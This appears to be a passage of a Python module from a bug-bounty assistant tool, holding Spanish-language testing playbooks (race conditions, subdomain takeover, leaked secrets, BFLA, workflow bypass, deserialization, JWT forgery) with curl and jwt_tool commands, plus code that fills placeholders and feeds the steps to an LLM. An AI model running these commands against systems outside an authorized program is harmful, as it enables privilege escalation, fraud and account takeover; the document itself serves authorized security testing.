                "2) Ábrela con la sesión de la Cuenta B activa: si lees sus datos desde tu origen, "
                "el impacto está demostrado. Usa solo tu cuenta de prueba."
            ),
            "command": "",
            "screenshot": "Captura del navegador en tu origen externo mostrando datos autenticados de la cuenta de prueba obtenidos vía CORS.",
        },
    ],
    "race": [
        {
            "title": "Preparar la petición de una acción de un solo uso",
            "detail": (
                "1) Identifica una acción que debería ocurrir una sola vez (canjear cupón/saldo, "
                "aceptar invitación, retirar, votar).\n"
                "2) Captúrala en Burp y envíala a Repeater. En Burp Pro, agrúpala en una pestaña de "
                "grupo para el envío en paralelo (single-packet attack)."
            ),
            "command": "",
            "screenshot": "Captura de la petición de la acción de un solo uso en Repeater, lista para lanzarse en paralelo.",
        },
        {
            "title": "Lanzar múltiples peticiones en paralelo y contar el efecto",
            "detail": (
                "1) En Burp Pro: en el grupo de pestañas, «Send group in parallel (single-packet "
                "attack)». Sin Pro, usa el comando de abajo para disparar ~20 peticiones a la vez.\n"
                "2) Comprueba el estado final: si el cupón/saldo se aplicó más veces de las "
                "permitidas, es una race condition con impacto económico.\n"
                "3) Usa importes mínimos y tu propia cuenta; revierte el efecto si el programa lo "
                "permite."
            ),
            "command": "seq 1 20 | xargs -P 20 -I_ curl -sk -o /dev/null -w '%{http_code}\\n' -X POST '{asset}' -H 'Authorization: Bearer <TOKEN>' -d 'code=CUPONUNICO'",
            "screenshot": "Captura mostrando el conteo final (p. ej. el saldo/cupón aplicado N veces) que demuestra que la acción de un solo uso se ejecutó varias veces.",
            "expected": "La acción de un solo uso se aplicó más veces de las permitidas (p. ej. el cupón se canjeó varias veces con una sola solicitud lógica). Eso confirma race condition con impacto económico.",
        },
    ],
    "takeover": [
        {
            "title": "Verificar el CNAME colgante",
            "detail": (
                "1) Resuelve el CNAME del subdominio y comprueba a qué servicio externo apunta "
                "(GitHub Pages, Heroku, S3, Azure, Fastly…).\n"
                "2) Visita el subdominio: un error del proveedor tipo «NoSuchBucket», «There isn't "
                "a GitHub Pages site here» o «no such app» indica que el recurso está libre."
            ),
            "command": "dig CNAME {host} +short && curl -sk -i https://{host}",
            "screenshot": "Captura con la salida de dig mostrando el CNAME al proveedor externo y la respuesta del subdominio con el mensaje de recurso inexistente.",
            "expected": "dig muestra un CNAME a un servicio externo (GitHub Pages, Heroku, S3…) y al visitar el subdominio aparece un error de «recurso no existe» de ese proveedor. Eso indica que el CNAME está colgante y el servicio es reclamable.",
        },
        {
            "title": "Reclamar el recurso con una prueba inofensiva",
            "detail": (
                "1) Da de alta en el proveedor el recurso que el CNAME espera (el nombre del bucket "
                "/app/página) usando tu cuenta.\n"
                "2) Publica una página de PoC claramente identificada (p. ej. un texto «PoC "
                "takeover por <tu alias> para <programa>»), sin contenido malicioso.\n"
                "3) Vuelve a cargar el subdominio del objetivo: si muestra TU contenido, el takeover "
                "está probado. Libera el recurso tras documentarlo."
            ),
            "command": "",
            "screenshot": "Captura del subdominio del objetivo sirviendo tu página de PoC identificada, con la URL del objetivo en la barra de direcciones.",
            "expected": "Tras reclamar el recurso, al visitar el subdominio del objetivo se ve TU página de PoC (identificada). Eso confirma el subdomain takeover. Libera el recurso tras documentarlo.",
        },
    ],
    "secrets": [
        {
            "title": "Localizar el secreto exacto y su origen",
            "detail": (
                "1) Vuelve al fichero/respuesta donde apareció (bundle JS, .env, respuesta de API, "
                "commit) y abre el recurso completo.\n"
                "2) Copia el patrón del secreto y su contexto (nombre de variable, servicio al que "
                "pertenece). Anota desde cuándo está expuesto (mira versiones antiguas en Wayback "
                "si es web)."
            ),
            "command": "curl -sk '{asset}' | grep -niE '(api[_-]?key|secret|token|authorization|AKIA[0-9A-Z]{16})'",
            "screenshot": "Captura del fichero/respuesta con el secreto localizado y su contexto (nombre de variable/servicio). Tapa parcialmente el valor del secreto.",
            "expected": "Localizas un patrón de secreto (api_key, secret, token…) y su contexto: a qué servicio pertenece y qué variable es. Tapa el valor real antes de capturar.",
        },
        {
            "title": "Validar que el secreto es real con la llamada mínima",
            "detail": (
                "1) Comprueba su validez con la petición de menor impacto posible (un «quién soy» "
                "de la API, listar sólo tu propio recurso).\n"
                "2) NO exfiltres datos ni uses el secreto para acceder a información de terceros: "
                "con probar que autentica basta.\n"
                "3) Documenta qué permisos otorga para justificar la severidad (lectura, escritura, "
                "admin)."
            ),
            "command": "",
            "screenshot": "Captura de la respuesta que confirma que el secreto es válido (p. ej. un endpoint de identidad devolviendo 200), sin volcar datos sensibles.",
            "expected": "Con una sola petición de bajo impacto (p. ej. «quién soy» de la API) confirmas que el secreto es válido y qué permisos otorga. No exfiltres datos de terceros.",
        },
    ],
    "bfla": [
        {
            "title": "Descubrir el endpoint privilegiado",
            "detail": (
                "1) Encuentra rutas de administración o de otra función (en el JS, en la "
                "documentación, en /api/admin/*, en respuestas de la propia app).\n"
                "2) Con la Cuenta A (usuario sin privilegios) y Burp, observa qué endpoints usa el "
                "rol alto si tienes acceso a uno, o deduce la ruta por convención."
            ),
            "command": "curl -sk '{asset}' -H 'Authorization: Bearer <TOKEN-USUARIO-NORMAL>'",
            "screenshot": "Captura del origen del endpoint privilegiado (JS/doc/respuesta) que un usuario normal no debería poder invocar.",
            "expected": "Identificas una ruta de administración u otra función privilegiada (en el JS, la documentación o /api/admin/*) que un usuario normal no debería invocar.",
        },
        {
            "title": "Invocar la función privilegiada con un usuario normal",
            "detail": _repeater(
                "3) Toma una petición de un endpoint privilegiado y reemplaza el token/cookie por "
                "el de la Cuenta A (sin privilegios), manteniendo el resto igual.\n"
                "4) Envía: si responde 200 y ejecuta la acción de administración, la autorización "
                "se controla solo en la UI y no en el servidor (BFLA)."
            ),
            "command": "curl -sk -X POST '{asset}' -H 'Authorization: Bearer <TOKEN-USUARIO-NORMAL>' -H 'Content-Type: application/json' -d '{}'",
            "screenshot": "Captura de Repeater con el endpoint de administración ejecutado usando el token de un usuario normal (Status 200 y la acción aplicada).",
            "expected": "Con el token de un usuario normal, el endpoint privilegiado responde 200 y ejecuta la acción de administración. Eso confirma BFLA: la autorización solo está en la UI, no en el servidor.",
        },
    ],
    "business_logic": [
        {
            "title": "Mapear el flujo de varios pasos y localizar el salto",
            "detail": (
                "1) Con Burp interceptando, navega el flujo completo con la Cuenta A (p. ej. registro → verificación → pago → confirmación).\n"
                "2) En Proxy > HTTP history anota cada petición y su orden.\n"
                "3) Identifica el paso final (el que aplica el cambio/entrega el recurso) y comprueba si se puede llamar directamente sin haber hecho los pasos previos.\n"
                "4) Si el servidor acepta el paso final sin validar el estado previo, hay bypass de workflow."
            ),
            "command": "curl -s -i '{asset}' -H 'Authorization: Bearer <TOKEN_DE_A>' -H 'Content-Type: application/json' -H 'User-Agent: <tu-usuario>-BugBountyAI' | head -n 40",
            "screenshot": "Captura de HTTP history mostrando todas las peticiones del flujo y la petición al paso final ejecutada directamente.",
            "expected": "El paso final del flujo devuelve 200 y aplica el cambio aunque no hayas ejecutado los pasos previos. Eso confirma que el estado no se valida en servidor.",
        },
        {
            "title": "Confirmar el impacto con una sesión limpia",
            "detail": (
                "1) Repite el paso final desde un perfil limpio (sin cookies previas del flujo) para descartar estado residual.\n"
                "2) Si sigue funcionando, documenta la petición mínima y el cambio aplicado.\n"
                "3) Usa solo tus propias cuentas de prueba y cambios inocuos."
            ),
            "command": "curl -s -i '{asset}' -H 'Authorization: Bearer <TOKEN_DE_A>' -H 'Content-Type: application/json' -d '{\"step\":\"final\",\"action\":\"confirm\"}' | head -n 40",
            "screenshot": "Captura de la petición al paso final desde sesión limpia devolviendo 200 y aplicando el cambio.",
            "expected": "Desde una sesión limpia el paso final sigue funcionando. Eso confirma el bypass de workflow sin depender de pasos previos.",
        },
    ],
    "insecure_deserialization": [
        {
            "title": "Identificar el punto de deserialización",
            "detail": (
                "1) Busca entradas que reciban objetos serializados: cookies en formato base64, parámetros con `rO0AB` (Java), `phar://` (PHP), pickle, o headers como `X-Data` con contenido codificado.\n"
                "2) En Burp, intercepta una petición que envíe un objeto serializado y cópiala a Repeater.\n"
                "3) Prueba modificaciones mínimas del objeto serializado para ver si el servidor lo procesa o lanza error de deserialización."
            ),
            "command": "curl -s -i '{asset}' -H 'Cookie: session=<COOKIE_SERIALIZADO_DE_A>' -H 'User-Agent: <tu-usuario>-BugBountyAI' | head -n 40",
            "screenshot": "Captura de Repeater con el objeto serializado en la cookie/parámetro y la respuesta del servidor.",
            "expected": "Localizas un objeto serializado (base64, Java, PHP, pickle…) que el servidor deserializa. Anota su formato y dónde se envía.",
        },
        {
            "title": "Probar payload de PoC inofensivo (solo si el programa lo permite)",
            "detail": (
                "1) Genera un payload de deserialización inofensivo (p. ej. que ejecute `id` o `whoami`) con la herramienta correspondiente (ysoserial para Java, phpggc para PHP).\n"
                "2) Sustituye el objeto serializado en la petición y envía.\n"
                "3) Si la respuesta incluye la salida del comando o cambia el comportamiento, hay deserialización insegura. No entregues reverse shells persistentes."
            ),
            "command": "",
            "screenshot": "Captura de Repeater con el payload de deserialización y la respuesta del servidor (salida inofensiva o cambio de comportamiento).",
            "expected": "El servidor procesa el objeto manipulado y ejecuta el payload de PoC (muestra salida de `id`, `whoami`, o cambia el comportamiento). Eso confirma deserialización insegura.",
        },
    ],
    "jwt": [
        {
            "title": "Decodificar el JWT y analizar claims",
            "detail": (
                "1) Captura el JWT en la cabecera Authorization (`Bearer <TOKEN>`) o en una cookie desde HTTP history.\n"
                "2) Pégalo en Burp Decoder o jwt.io y decodifica header y payload.\n"
                "3) Fíjate en `alg` (algoritmo), `exp` (expiración), y claims de rol/usuario (`role`, `is_admin`, `sub`).\n"
                "4) Si `alg` es `none`, o el token no tiene firma comprobada, anótalo como candidato a manipulación."
            ),
            "command": "jwt_tool <TOKEN> -I",
            "screenshot": "Captura del JWT decodificado mostrando alg, exp y claims. Tapa el valor completo del token.",
            "expected": "Ves el header y payload del JWT: algoritmo, expiración y claims. Identificas vectores de ataque (alg=none, firma débil, claims modificables).",
        },
        {
            "title": "Manipular el JWT y reenviarlo",
            "detail": _repeater(
                "3) Prueba vectores: cambiar `alg` a `none` y vaciar la firma; cambiar un claim de rol (user → admin); reutilizar un token tras logout.\n"
                "4) Envía el token manipulado a un endpoint protegido y compara Status/contenido.\n"
                "5) Si una variante manipulada sigue autenticada o escala privilegios, es reportable."
            ),
            "command": "jwt_tool <TOKEN> -X a -I -pc role -pv admin",
            "screenshot": "Captura de Repeater enviando el token manipulado a un endpoint protegido y recibiendo 200 con privilegios o datos ajenos.",
            "expected": "El servidor acepta el token manipulado (200) y te devuelve datos o privilegios de administrador, o acepta un token caducado. Eso confirma fallo de autenticación/autorización vía JWT.",
        },
    ],
}


_PROXY_HINTS = (
    "http history", "repeater", "intruder", "collaborator", "proxy", "navega",
    "navegador", "burp", "intercept", "intercepta", "decoder", "captura la petición",
    "captura una petición", "captura una peticion", "localiza la petición",
    "localiza la peticion", "cookie", "sesión", "sesion",
)


def step_needs_proxy(step: dict) -> bool:
    """True si el paso necesita el proxy de Burp activo en el navegador."""
    if isinstance(step, dict) and step.get("proxy") is True:
        return True
    blob = " ".join(str(step.get(k) or "") for k in ("title", "detail", "screenshot", "expected")
                    if isinstance(step, dict)).lower()
    return any(h in blob for h in _PROXY_HINTS)


PROXY_NOTE = ("\n\n🌐 PROXY DE BURP: activa el proxy del navegador (127.0.0.1:8080) antes de este "
              "paso (FoxyProxy > activado, o Configuración > Red > Proxy manual). Sin el proxy "
              "activo no verás la petición en Burp > Proxy > HTTP history.")


def instantiate(category: str, finding: dict) -> list[dict]:
    """Return the playbook steps for a category, with {asset}/{host}/{asset_b} filled in."""
    from . import scope  # local import to avoid cycles

    steps = PLAYBOOKS.get(category)
    if not steps:
        return []
    asset = str(finding.get("asset") or "").strip() or "{el activo afectado}"
    host = scope.host_of(asset) or asset
    # A sibling asset where the object id is swapped for the victim's (best-effort).
    asset_b = asset
    import re
    m = re.search(r"(\d+)(?!.*\d)", asset)
    if m:
        try:
            asset_b = asset[:m.start()] + str(int(m.group(1)) + 1) + asset[m.end():]
        except ValueError:
            asset_b = asset

    def fill(text: str) -> str:
        return (text or "").replace("{asset_b}", asset_b).replace("{asset}", asset).replace("{host}", host)

    out = []
    for st in steps:
        proxy = step_needs_proxy(st)
        detail = fill(st.get("detail", ""))
        if proxy and "PROXY DE BURP" not in detail.upper():
            detail = detail + PROXY_NOTE
        out.append({
            "title": st["title"],
            "detail": detail,
            "command": fill(st.get("command", "")),
            "screenshot": fill(st.get("screenshot", "")),
            "expected": fill(st.get("expected", "")),
            "proxy": proxy,
        })
    return out


def placeholders_glossary() -> str:
    """Glosario de los placeholders que aparecen en los comandos, escrito para un no experto."""
    return (
        "GLOSARIO DE VALORES A RELLENAR (sustituye todo lo que va entre <> por tus datos reales):\n"
        "- {asset}: la URL completa del objetivo que está dentro del scope (p. ej. "
        "https://app.objetivo.com/api/usuarios/42). Nunca uses un dominio ajeno al programa.\n"
        "- {asset_b}: la misma URL pero con el ID cambiado al de la Cuenta B (víctima).\n"
        "- <TOKEN_DE_A>: el token o cookie de sesión de tu Cuenta A (atacante). Cópialo de las "
        "DevTools (pestaña Network > cabeceras: Authorization o Cookie) o de Burp HTTP history.\n"
        "- <TOKEN_DE_B> / <TOKEN-USUARIO-NORMAL>: el token de sesión de la Cuenta B (víctima) o de "
        "un usuario sin privilegios.\n"
        "- <COOKIE_DE_A>: el valor completo de la cookie de sesión de la Cuenta A.\n"
        "- <tu-usuario>: tu nombre de usuario/alias en el programa (se usa en la cabecera "
        "User-Agent para identificarte como investigador autorizado).\n"
        "- <TU-ID>.oastify.com: tu subdominio único de Burp Collaborator / interactsh (copialo de la "
        "pestaña Collaborator de Burp o ejecuta interactsh-client).\n"
        "- <CUPONUNICO>: un cupón/saldo que tú mismo creaste y que solo tú puedes canjear.\n"
        "- request.txt: un fichero con la petición vulnerable copiada desde Burp (clic derecho > "
        "Copy to file).\n"
        "Nunca pongas credenciales reales de terceros, ni datos personales de usuarios ajenos, ni "
        "webshells destructivas. Todo se prueba con tus propias cuentas de prueba y PoCs inocuos."
    )


def reference_text(category: str, finding: dict) -> str:
    """Compact playbook text handed to the LLM as a reference to expand (not shrink)."""
    steps = instantiate(category, finding)
    if not steps:
        return ""
    lines = [f"PLAYBOOK DE REFERENCIA ({category}) — amplíalo y adáptalo al hallazgo real, "
             "sin reducir el nivel de detalle ni omitir pasos de Burp/cuentas. Si un paso necesita "
             "el proxy de Burp, dilo explícitamente y marca `\"proxy\": true`:"]
    for i, st in enumerate(steps, 1):
        lines.append(f"{i}. {st['title']}\n{st['detail']}")
        if st.get("expected"):
            lines.append(f"   esperas encontrar: {st['expected']}")
        if st.get("command"):
            lines.append(f"   comando: {st['command']}")
        if st.get("proxy"):
            lines.append("   proxy: SÍ — activa el proxy de Burp (127.0.0.1:8080) en el navegador")
    try:
        from . import payloads as _payloads
        pcs = _payloads.by_category(category)
        if pcs:
            lines.append("PAYLOADS DE REFERENCIA (usa los que apliquen y adáptalos):")
            for p in pcs[:8]:
                lines.append(f"   - {p['title']}: {p['payload']}")
    except Exception:  # noqa: BLE001
        pass
    return "\n".join(lines)
